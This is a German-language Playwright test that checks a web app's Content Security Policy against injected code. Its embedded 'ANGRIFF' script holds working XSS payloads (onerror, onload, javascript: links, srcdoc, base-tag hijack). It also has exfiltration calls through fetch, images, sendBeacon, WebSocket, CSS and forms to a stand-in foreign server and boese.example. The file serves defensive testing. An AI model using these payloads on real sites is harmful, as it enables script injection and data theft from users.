# Zweites Schutznetz (CSP): Fremder Code läuft nicht, auch wenn er in die Seite käme. Dass die App damit normal arbeitet, prüfen alle anderen Tests:
# gemeinsam.py zählt jede Meldung des Schutznetzes als Fehler.
from gemeinsam import *
import json,re,http.server,threading
# ein fremder Server: was hier ankommt, ist aus der App hinausgegangen
angekommen=[]
class Fremd(http.server.BaseHTTPRequestHandler):
    def do_GET(s): angekommen.append(s.path); s.send_response(200); s.send_header('access-control-allow-origin','*'); s.end_headers()
    do_POST=do_GET
    def log_message(s,*a): pass
fremd=http.server.ThreadingHTTPServer(('127.0.0.1',0),Fremd); threading.Thread(target=fremd.serve_forever,daemon=True).start(); FR=f'127.0.0.1:{fremd.server_port}'
HIER=os.path.realpath(os.path.dirname(os.path.abspath(__file__))+'/..'); W_=os.environ['W']; WWW=os.environ['WWW']
with sync_playwright() as p:
    b=browser(p); drin=lambda g:g.wait_for_selector('#nav:not([hidden])')
    a=phone(b); reg(a,'a@x.ch','Dave Test','29'); csp=a.get_attribute('meta[http-equiv="Content-Security-Policy"]','content'); regeln={x.split(' ',1)[0]:x.split(' ',1)[1] for x in csp.split('; ')}
    ok('nur ein Skript in der Seite, mit Prüfsumme, dazu Dateien von der eigenen Adresse (3d/film.js), sonst von nirgends',re.fullmatch(r"'self' 'sha256-[A-Za-z0-9+/]{43}='",regeln['script-src']) and a.locator('script').count()==1,regeln['script-src']); ok('alles andere zu',regeln['default-src']=="'none'" and regeln['object-src']=="'none'" and regeln['base-uri']=="'none'" and regeln['form-action']=="'none'" and regeln['frame-src']=="'none'")
    ok('Verbindungen nur zur eigenen Adresse und zur Datenbank',regeln['connect-src']==f"'self' {B[:-1]}" and '*' not in csp and 'unsafe-eval' not in csp,regeln['connect-src']); ok('bis hier keine Meldung',not errs,errs)
    # So käme fremder Code herein, wenn es irgendwo eine Lücke gäbe
    ANGRIFF='''async([fr,form])=>{const e={},t=ms=>new Promise(r=>setTimeout(r,ms)),d=document.createElement('div');document.body.append(d);
      d.innerHTML='<img src="x-gibt-es-nicht.png" onerror="window.boese1=1"><svg onload="window.boese2=1"></svg><a id="jl" href="javascript:window.boese3=1">x</a><iframe srcdoc="<script>parent.boese4=1<\\/script>"></iframe><details open ontoggle="window.boese5=1"><summary>x</summary></details>';
      const s=document.createElement('script');s.textContent='window.boese6=1';document.body.append(s);const f=document.createElement('script');f.src='http://'+fr+'/skript.js';document.body.append(f);
      document.getElementById('jl').click();const n=document.createElement('base');n.href='https://boese.example/';document.head.append(n);e.basis=document.baseURI;n.remove();
      setTimeout("window.boese7=1",0);
      for(const [k,u] of [['fetch','http://'+fr+'/fetch'],['fetch2','https://boese.example/']])try{await fetch(u);e[k]='ging'}catch(x){e[k]='zu'}
      e.bild=await new Promise(r=>{const i=new Image();i.onload=()=>r('ging');i.onerror=()=>r('zu');i.src='http://'+fr+'/bild?daten=geheim';});
      try{new WebSocket('ws://'+fr+'/ws')}catch(x){}navigator.sendBeacon('http://'+fr+'/beacon','geheim');d.insertAdjacentHTML('beforeend',`<div style="background:url(http://${fr}/stil);width:9px;height:9px"></div><style>.x{background:url(http://${fr}/stil2)}</style><i class="x">x</i><video src="http://${fr}/video"></video><link rel="stylesheet" href="http://${fr}/css"><form action="http://${fr}/formular" method="post"><button id="fo">x</button></form>`);if(form)document.getElementById('fo').click();
      await t(800);e.lief=Object.keys(window).filter(k=>k.startsWith('boese'));d.remove();s.remove();f.remove();return e;}'''
    r=a.evaluate(ANGRIFF,[FR,True])
    ok('eingeschleuster Code läuft auf keinem Weg',r['lief']==[],r); ok('Daten gehen nirgends hin: Beim fremden Server kommt nichts an',angekommen==[] and r['fetch']=='zu' and r['fetch2']=='zu' and r['bild']=='zu' and r['basis'].startswith(B) and a.url.startswith(B),(angekommen,r))
    n=len([x for x in errs if 'Content Security Policy' in x]); ok('das Schutznetz meldet jeden Versuch',n>=9,n); errs.clear(); a.close()
    o=b.new_context(bypass_csp=True).new_page(); o.goto(B+'blackbucks-app/'); o.wait_for_selector('#to-signup'); r=o.evaluate(ANGRIFF,[FR,False]); ok('Gegenprobe ohne Schutznetz: derselbe Code läuft und schickt Daten hinaus',len(r['lief'])>=5 and r['fetch']=='ging' and {'/fetch','/bild?daten=geheim'}<=set(angekommen),(r['lief'],sorted(set(angekommen)))); o.context.close()
    ok('keine Fehler im Browser, auch nicht vom Schutznetz',not errs,errs)
